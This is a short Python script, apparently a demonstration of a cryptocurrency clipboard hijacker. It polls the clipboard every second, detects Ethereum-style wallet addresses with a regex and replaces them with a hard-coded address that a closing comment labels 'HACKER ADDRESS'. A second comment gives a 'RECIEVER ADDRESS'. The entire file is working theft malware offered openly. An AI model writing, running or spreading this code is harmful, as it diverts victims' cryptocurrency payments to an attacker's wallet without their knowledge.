import pyperclip
import time
import re

# Define a fake wallet address
fake_wallet = "0x3B932e1BBE73076995faE219f0B05F6546733EDF"

# Define a regular expression for cryptocurrency wallet addresses
wallet_pattern = re.compile(r"^0x[a-fA-F0-9]{40}$")

print("Monitoring clipboard for cryptocurrency wallet addresses...")

# Monitor clipboard continuously
while True:
    try:
        # Get clipboard content
        clipboard_content = pyperclip.paste()

        # Check if it matches the wallet pattern
        if wallet_pattern.match(clipboard_content):
            print(f"Detected wallet address: {clipboard_content}")
            print(f"Replacing with fake wallet address: {fake_wallet}")

            # Replace clipboard content with fake wallet address
            pyperclip.copy(fake_wallet)

        # Wait before checking clipboard again
        time.sleep(1)
    except KeyboardInterrupt:
        print("\nExiting clipboard hijacker.")
        break
    except Exception as e:
        print(f"Error: {e}")
        break


#RECIEVER ADDRESS
#0xdadB0d80178819F2319190D340ce9A924f783711

#HACKER ADDRESS
#0x3B932e1BBE73076995faE219f0B05F6546733EDF